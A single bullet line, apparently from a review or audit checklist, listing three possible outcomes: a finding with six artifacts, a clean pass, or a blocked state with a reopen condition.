- Outcome: finding with the six artifacts, clean pass, or blocked with a reopen condition.
